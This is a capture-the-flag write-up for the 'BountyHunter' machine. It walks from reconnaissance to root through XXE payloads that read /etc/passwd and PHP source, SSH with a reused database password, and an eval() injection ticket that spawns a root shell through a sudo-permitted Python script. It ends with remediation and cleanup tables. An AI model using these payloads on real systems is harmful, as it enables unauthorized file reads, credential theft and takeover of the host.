<img src="Images/BountyHunter%20-%20logo.png" width="240">

# Attack Chain

```
Nmap → 22/tcp SSH, 80/tcp HTTP (Apache 2.4.41)
 └─► ffuf → portal.php, db.php (blank page), resources/
  └─► portal.php → bounty report form (beta)
   └─► Burp → request body = base64 + URL-encoded XML
    └─► XXE (SYSTEM file:// entity) → arbitrary file read (/etc/passwd)
     └─► php://filter base64-encode → db.php source → DB credentials
      └─► password reuse → SSH as development
       └─► sudo -l → (root) NOPASSWD python3.8 ticketValidator.py
        └─► eval() injection in .md ticket code → shell as root
```

# Table of Contents

- [Recon](#recon)
    - [Nmap](#nmap)
    - [Web](#web)
    - [Directory Listing](#directory-listing)
    - [Portal](#portal)
- [XXE](#xxe)
    - [Confirmation](#confirmation)
    - [Shell as development](#shell-as-development)
- [Privilege Escalation](#privilege-escalation)
- [Findings](#findings)
- [Remediation](#remediation)
- [Cleanup](#cleanup)

---

# Recon

## Nmap

```
nmap -sVC 10.129.*.* -oA scans/bounty

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 d44cf5799a79a3b0f1662552c9531fe1 (RSA)
|   256 a21e67618d2f7a37a7ba3b5108e889a6 (ECDSA)
|_  256 a57516d96958504a14117a42c1b62344 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Bounty Hunters
|_http-server-header: Apache/2.4.41 (Ubuntu)
```

Two services were exposed: OpenSSH on port 22 and an Apache web server on port 80.

## Web

The site presented a company with the tagline `"We are a team of bug bounty hunters looking for clients."`

![BountyHunter - default web](Images/BountyHunter%20-%20default%20web.png)

## Directory Listing

```
ffuf -c -w /opt/lists/seclists/Discovery/Web-Content/raft-large-directories.txt -u "http://10.129.*.*/FUZZ" -e .php

assets                  [Status: 301, Size: 315, Words: 20, Lines: 10, Duration: 45ms]
db.php                  [Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 39ms]
resources               [Status: 301, Size: 318, Words: 20, Lines: 10, Duration: 44ms]
index.php               [Status: 200, Size: 25169, Words: 10028, Lines: 389, Duration: 38ms]
portal.php              [Status: 200, Size: 125, Words: 11, Lines: 6, Duration: 34ms]
js                      [Status: 301, Size: 311, Words: 20, Lines: 10, Duration: 4037ms]
css                     [Status: 301, Size: 312, Words: 20, Lines: 10, Duration: 4039ms]
server-status           [Status: 403, Size: 278, Words: 20, Lines: 10, Duration: 38ms]
```

`db.php` was present but returned a blank page.

## Portal

Following `portal.php` led to a page flagged as under development.

![BountyHunter - port under dev](Images/BountyHunter%20-%20port%20under%20dev.png)

The application ran on PHP and the page was not finished. The message read:

```
Portal under development. Go here to test the bounty tracker.
```

Following the `here` link led to a bounty report system in beta.

![BountyHunter - bounty report](Images/BountyHunter%20-%20bounty%20report.png)

# XXE

## Confirmation

We submitted random values through the form and inspected the request in Burp.

![BountyHunter - report request burp](Images/BountyHunter%20-%20report%20request%20burp.png)

The submitted value looked encoded, so we passed it through CyberChef and recovered base64-encoded XML.

![BountyHunter - cyberchef decode](Images/BountyHunter%20-%20cyberchef%20decode.png)

```xml
<?xml  version="1.0" encoding="ISO-8859-1"?>
        <bugreport>
        <title>a</title>
        <cwe>a</cwe>
        <cvss>a</cvss>
        <reward>a</reward>
        </bugreport>
```

Because the backend parsed XML supplied by the client, we tested for an XXE by declaring an external entity pointing at a local file, then base64- and URL-encoding the payload before submitting it:

```xml
<?xml  version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
        <bugreport>
        <title>&xxe;</title>
        <cwe>a</cwe>
        <cvss>a</cvss>
        <reward>a</reward>
        </bugreport>
```

![BountyHunter - XXE confirmed](Images/BountyHunter%20-%20XXE%20confirmed.png)

The entity was resolved and reflected in the response, confirming arbitrary local file read. Two interactive users existed on the target, `root` and `development`:

```
root:x:0:0:root:/root:/bin/bash
<SNIP>
development:x:1000:1000:Development:/home/development:/bin/bash
<SNIP>
```

## Shell as development

A raw file read on `db.php` returned nothing usable because PHP executes the file rather than displaying it. To recover the source, we wrapped the resource in a `php://filter` base64-encode stream, which returns the file contents as a base64 blob instead of executing them:

```xml
<?xml  version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=db.php"> ]>
        <bugreport>
        <title>&xxe;</title>
        <cwe>a</cwe>
        <cvss>a</cvss>
        <reward>a</reward>
        </bugreport>
```

![BountyHunter - source code db.php](Images/BountyHunter%20-%20source%20code%20db.php.png)

Decoding the returned base64 revealed the database configuration:

```
echo '<REDACTED>' | base64 -d

<?php
// TODO -> Implement login system with the database.
$dbserver = "localhost";
$dbname = "bounty";
$dbusername = "admin";
$dbpassword = "<REDACTED>";
$testuser = "test";
?>
```

We tested the database password against SSH in case it was reused for an OS account:

```
ssh development@10.129.*.*
development@10.129.*.*'s password:

development@bountyhunter:~$
```

The password was reused. We had a shell as `development` and could read the user flag.

# Privilege Escalation

A note left by `John` was present in the home directory:

```
development@bountyhunter:~$ cat contract.txt
Hey team,

I'll be out of the office this week but please make sure that our contract with Skytrain Inc gets completed.

This has been our first job since the "rm -rf" incident and we can't mess this up. Whenever one of you gets on please have a look at the internal tool they sent over. There have been a handful of tickets submitted that have been failing validation and I need you to figure out why.

I set up the permissions for you to test this. Good luck.

-- John
```

`sudo -l` showed that `development` could run a Python script as root without a password:

```
sudo -l
Matching Defaults entries for development on bountyhunter:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User development may run the following commands on bountyhunter:
    (root) NOPASSWD: /usr/bin/python3.8 /opt/skytrain_inc/ticketValidator.py
```

The source of the validator was readable:

```python
#Skytrain Inc Ticket Validation System 0.1
#Do not distribute this file.

def load_file(loc):
    if loc.endswith(".md"):
        return open(loc, 'r')
    else:
        print("Wrong file type.")
        exit()

def evaluate(ticketFile):
    #Evaluates a ticket to check for ireggularities.
    code_line = None
    for i,x in enumerate(ticketFile.readlines()):
        if i == 0:
            if not x.startswith("# Skytrain Inc"):
                return False
            continue
        if i == 1:
            if not x.startswith("## Ticket to "):
                return False
            print(f"Destination: {' '.join(x.strip().split(' ')[3:])}")
            continue

        if x.startswith("__Ticket Code:__"):
            code_line = i+1
            continue

        if code_line and i == code_line:
            if not x.startswith("**"):
                return False
            ticketCode = x.replace("**", "").split("+")[0]
            if int(ticketCode) % 7 == 4:
                validationNumber = eval(x.replace("**", ""))
                if validationNumber > 100:
                    return True
                else:
                    return False
    return False

def main():
    fileName = input("Please enter the path to the ticket file.\n")
    ticket = load_file(fileName)
    #DEBUG print(ticket)
    result = evaluate(ticket)
    if (result):
        print("Valid ticket.")
    else:
        print("Invalid ticket.")
    ticket.close

main()
```

The flaw was a code injection through `eval()` on a line taken from the attacker-supplied `.md` file. The only checks before the `eval` were that the file started with `# Skytrain Inc`, that the second line started with `## Ticket to` , that the ticket-code line started with `**`, and that the first segment before `+` was an integer satisfying `n % 7 == 4`. The rest of the line was passed unchanged to `eval()`, so any Python appended after a valid integer was executed.

`eval` evaluates and runs the expression it is given, so an entity such as `__import__('os').system(...)` runs a shell command at evaluation time, regardless of the later `validationNumber > 100` check. The smallest integer satisfying the modulo check was `4` (and `11`, `18`, … all work).

We crafted a ticket that executed a command to confirm the context:

```
# Skytrain Inc
## Ticket to HackThePlanet
__Ticket Code:__
**11+__import__('os').system('id')
```

Running the validator under sudo showed the command executing as root:

```
development@bountyhunter:~$ sudo /usr/bin/python3.8 /opt/skytrain_inc/ticketValidator.py
Please enter the path to the ticket file.
./ticket.md
Destination: HackThePlanet
uid=0(root) gid=0(root) groups=0(root)
Invalid ticket.
```

We then swapped the payload for an interactive shell, preserving privileges with `-p`:

```
**11+__import__('os').system('/bin/bash -p')
```

```
development@bountyhunter:~$ sudo /usr/bin/python3.8 /opt/skytrain_inc/ticketValidator.py
Please enter the path to the ticket file.
./ticket.md
Destination: HackThePlanet
root@bountyhunter:/home/development# id
uid=0(root) gid=0(root) groups=0(root)
```

We had a shell as root and could read the root flag.

> [!TIP]
> **Machine Rooted**


# Findings

| Finding                                                                 | Severity | Impact                                                                | Remediation                                                                       |
| ----------------------------------------------------------------------- | -------- | --------------------------------------------------------------------- | --------------------------------------------------------------------------------- |
| `eval()` on attacker-controlled ticket data in a sudo-executable script | High     | Arbitrary code execution as root, full host compromise                | Parse and sum the integers explicitly; never pass external input to `eval`/`exec` |
| XXE in the bug-report endpoint                                          | High     | Arbitrary local file read as the web user (`/etc/passwd`, PHP source) | Disable DTD and external-entity resolution in the XML parser                      |
| Hardcoded DB credentials reused for the `development` SSH account       | Medium   | Lateral movement and interactive shell from a leaked config file      | Use unique per-service secrets; keep config outside the web root and VCS          |
| Exposed `db.php` / directory listing                                    | Low      | Source and path disclosure that aids exploitation                     | Deny direct access to config files and disable Apache indexing                    |

# Remediation

|Priority|Recommendation|
|---|---|
|1|Remove the `eval()` call in `ticketValidator.py`; validate the ticket code by parsing integers and rejecting any non-numeric token. Review every `sudo` NOPASSWD entry so no injectable script runs as root.|
|2|Harden the XML parser against XXE on the bug-report endpoint: disable DTD processing and external entities (e.g. `libxml_disable_entity_loader(true)`, no `LIBXML_NOENT`).|
|3|Rotate the exposed MySQL credentials and stop reusing them for OS accounts; enforce unique secrets per service.|
|4|Disable Apache directory indexing (`Options -Indexes`) and block direct retrieval of PHP config files such as `db.php`.|

# Cleanup

| File                          | Action                                                          |
| ----------------------------- | --------------------------------------------------------------- |
| `/home/development/ticket.md` | Deleted the crafted `ticket.md` file from `/home/development/`. |

<div align="center">
  <img src="Images/BountyHunter%20-%20pwned.png" width="600" alt="BountyHunter has been Pwned">
</div>
